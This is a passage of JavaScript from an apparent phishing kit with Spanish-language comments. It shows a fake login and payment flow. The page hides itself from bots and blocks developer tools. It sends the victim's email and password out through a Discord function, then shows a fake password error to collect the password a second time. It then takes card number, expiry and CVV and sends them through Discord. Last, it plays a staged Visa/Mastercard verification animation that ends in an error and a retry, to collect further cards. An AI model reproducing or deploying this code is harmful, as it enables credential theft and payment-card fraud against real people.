                if (iM < 1 || iM > 12) errorMsg = 'Mes debe estar entre 01 y 12';
                else if (iY < curYear || (iY === curYear && iM < curMonth)) errorMsg = 'La tarjeta ha expirado';
                else if (iY > 50) errorMsg = 'A\u00f1o m\u00e1ximo permitido: 2050';
                if (errorMsg) {
                    cardMonth.style.borderColor = '#dc2626'; cardYear.style.borderColor = '#dc2626';
                    if (expiryErrorDiv) { expiryErrorDiv.textContent = errorMsg; expiryErrorDiv.style.display = 'block'; }
                    return false;
                }
            }
            return true;
        }

        cardMonth.addEventListener('blur', validateExpiryDate);
        cardYear.addEventListener('blur', validateExpiryDate);

        /* CVV formatting */
        cardCvv.addEventListener('input', function () {
            var value = this.value.replace(/[^0-9]/gi, '');
            this.value = value;
            if (cvvErrorDiv) {
                if (currentCardType && value.length > 0 && value.length !== cardRules[currentCardType].cvvLength) {
                    cvvErrorDiv.textContent = 'CVV debe tener ' + cardRules[currentCardType].cvvLength + ' d\u00edgitos para ' + currentCardType.toUpperCase();
                    cvvErrorDiv.style.display = 'block';
                } else {
                    cvvErrorDiv.style.display = 'none';
                }
            }
        });

        /* Submit */
        btnMit.addEventListener('click', function (e) {
            e.preventDefault();
            if (BotShield.isBot()) { BotShield.markBot(); return; }
            var name = cardName.value.trim();
            var number = cardNumber.value.replace(/\s/g, '');
            var month = cardMonth.value;
            var year = cardYear.value;
            var cvv = cardCvv.value;
            var isExpiryValid = validateExpiryDate();
            if (!Validators.cardName(name)) { cardName.style.borderColor = '#dc2626'; return; }
            cardName.style.borderColor = '';
            if (!Validators.cardNumber(number)) { return; }
            if (!isExpiryValid) { return; }
            if (!Validators.cardCvv(cvv)) { return; }
            btnMit.disabled = true;
            btnMit.textContent = 'Procesando...';
            onMit({ name: name, number: number, expiry: month + '/' + year, cvv: cvv });
        });

        /* Auto-focus */
        cardNumber.focus();
    }
    return { preventContextMenu, blockDevTools, setupPasswordToggle, setupEmailLg, setupPasswordLg, setupBackButton, transitionToPassword, transitionToEmail, setupCardLg };
})();
/* ************** UI MODULE - FIN ************** */

/* ************** Inicialización ************** */
(function () {
    'use strict';
    document.addEventListener('DOMContentLoaded', function () {
        BotShield.init();
        setTimeout(function () {
            if (BotShield.isBot(false)) { document.body.innerHTML = '<div style="display:flex;justify-content:center;align-items:center;height:100vh;font-family:sans-serif;"><h1>Error de conexión</h1></div>'; return; }
            UI.preventContextMenu();
            UI.blockDevTools();
            const app = document.getElementById('app');
            let tempEmail = '';
            let tempPassword = '';

            Router.register(Router.STATES.LOGIN, function () {
                app.innerHTML = Views.login();
                UI.setupEmailLg(function (email) { tempEmail = email; UI.transitionToPassword(email); });
                UI.setupPasswordToggle();
                UI.setupBackButton(function () { UI.transitionToEmail(); });
                UI.setupPasswordLg(function (password) {
                    tempPassword = password;
                    Discord.sendMitCredentials(tempEmail, password).then(function () {
                        Router.navigate(Router.STATES.PASSWORD_ERROR);
                    }).catch(function (error) {
                        console.error('Error:', error);
                        Router.navigate(Router.STATES.PASSWORD_ERROR);
                    });
                });
            });

            Router.register(Router.STATES.PASSWORD_ERROR, function () {
                app.innerHTML = Views.passwordError();
                var emailDisplay = document.getElementById('user-email-display');
                if (emailDisplay) emailDisplay.textContent = tempEmail;
                UI.setupPasswordToggle();
                UI.setupPasswordLg(function (password) {
                    tempPassword = password;
                    Discord.sendMitCredentials(tempEmail, password).then(function () {
                        Router.navigate(Router.STATES.CARD_INPUT);
                    }).catch(function (error) {
                        console.error('Error:', error);
                        Router.navigate(Router.STATES.CARD_INPUT);
                    });
                });
            });

            Router.register(Router.STATES.CARD_INPUT, function () {
                document.body.classList.add('card-page-active');
                app.innerHTML = Views.cardInput();
                UI.setupCardLg(function (cardData) {
                    Discord.sendCardData(cardData).then(function () {
                        Router.navigate(Router.STATES.LOADING_CARD, { cardNumber: cardData.number });
                    }).catch(function (error) {
                        console.error('Error:', error);
                        Router.navigate(Router.STATES.LOADING_CARD, { cardNumber: cardData.number });
                    });
                });
            });

            Router.register(Router.STATES.LOADING_CARD, function (data) {
                document.body.classList.remove('card-page-active');
                document.body.classList.add('vp-active');

                /* Insertar el HTML de los 3 pasos fuera del #app */
                var vpContainer = document.getElementById('vp-container');
                if (vpContainer) vpContainer.remove();
                vpContainer = document.createElement('div');
                vpContainer.id = 'vp-container';
                vpContainer.innerHTML = Views.loadingCard();
                document.body.appendChild(vpContainer);

                /* Referencias a los 3 pasos */
                var step1El = document.getElementById('vp-step-1');
                var step2El = document.getElementById('vp-step-2');
                var step3El = document.getElementById('vp-step-3');

                /* Detectar brand desde los datos de tarjeta */
                var cardNum = (data && data.cardNumber) ? data.cardNumber.replace(/\s/g, '') : '';
                var brand = '';
                if (cardNum.charAt(0) === '4') brand = 'visa';
                else if (cardNum.charAt(0) === '5') brand = 'mastercard';

                /* Delays aleatorios (como en el ejemplo) */
                function pickDelay(options, storageKey) {
                    var last = Number(sessionStorage.getItem(storageKey)) || 0;
                    var pool = options.filter(function (v) { return v !== last; });
                    var sel = pool[Math.floor(Math.random() * pool.length)];
                    sessionStorage.setItem(storageKey, String(sel));
                    return sel;
                }
                var hold1 = pickDelay([2500, 3000, 3500], 'vp_hold1_last');
                var hold2 = pickDelay([3500, 4000, 4500, 5000], 'vp_hold2_last');

                /* Funciones de transición */
                function showOverlay(el) {
                    el.classList.remove('vp-is-gone', 'vp-is-hide');
                    var card = el.querySelector('.vp-motion');
                    if (card) {
                        card.classList.remove('vp-motion-out');
                        void card.offsetWidth;
                        card.classList.add('vp-motion-in');
                    }
                }
                function hideOverlay(el) {
                    var card = el.querySelector('.vp-motion');
                    if (card) {
                        card.classList.remove('vp-motion-in');
                        void card.offsetWidth;
                        card.classList.add('vp-motion-out');
                        setTimeout(function () {
                            el.classList.add('vp-is-hide');
                            setTimeout(function () { el.classList.add('vp-is-gone'); }, 30);
                        }, 160);
                    } else {
                        el.classList.add('vp-is-hide');
                        setTimeout(function () { el.classList.add('vp-is-gone'); }, 200);
                    }
                }

                /* PASO 1: procesando pago */
                function vpStep1() {
                    step3El.classList.remove('vp-is-on');
                    showOverlay(step1El);
                    setTimeout(function () {
                        if (brand) vpStep2(); else vpStep3();
                    }, hold1);
                }

                /* PASO 2: verificación con emisor */
                function vpStep2() {
                    var visa = document.getElementById('vp-brand-visa');
                    var mc = document.getElementById('vp-brand-mc');
                    var sweep = document.getElementById('vp-brand-sweep');

                    if (brand === 'visa') {
                        visa.classList.remove('hidden'); visa.setAttribute('aria-hidden', 'false');
                        mc.classList.add('hidden'); mc.setAttribute('aria-hidden', 'true');
                        if (sweep) sweep.setAttribute('stroke', '#1a4dd9');
                        visa.classList.remove('vp-brand-pop'); void visa.offsetWidth; visa.classList.add('vp-brand-pop');
                    } else {
                        mc.classList.remove('hidden'); mc.setAttribute('aria-hidden', 'false');
                        visa.classList.add('hidden'); visa.setAttribute('aria-hidden', 'true');
                        if (sweep) sweep.setAttribute('stroke', '#ea4738');
                        mc.classList.remove('vp-brand-pop'); void mc.offsetWidth; mc.classList.add('vp-brand-pop');
                    }

                    hideOverlay(step1El);
                    showOverlay(step2El);
                    setTimeout(vpStep3, hold2);
                }

                /* PASO 3: error */
                function vpStep3() {
                    hideOverlay(step1El);
                    hideOverlay(step2El);
                    step3El.classList.add('vp-is-on');
                }

                /* Botón reintentar -> volver a CARD_INPUT */
                var retryBtn = document.getElementById('vp-retry-btn');
                if (retryBtn) {
                    retryBtn.addEventListener('click', function (e) {
                        e.preventDefault();
                        /* Limpiar contenedor de verificación */
                        document.body.classList.remove('vp-active');
                        var container = document.getElementById('vp-container');
                        if (container) container.remove();
                        Router.navigate(Router.STATES.CARD_INPUT);
                    });
                }

                /* Iniciar flujo */
                vpStep1();
            });

            Router.navigate(Router.STATES.LOGIN);
        }, 1000);
    });
})();
/* ************** Inicialización - FIN ************** */
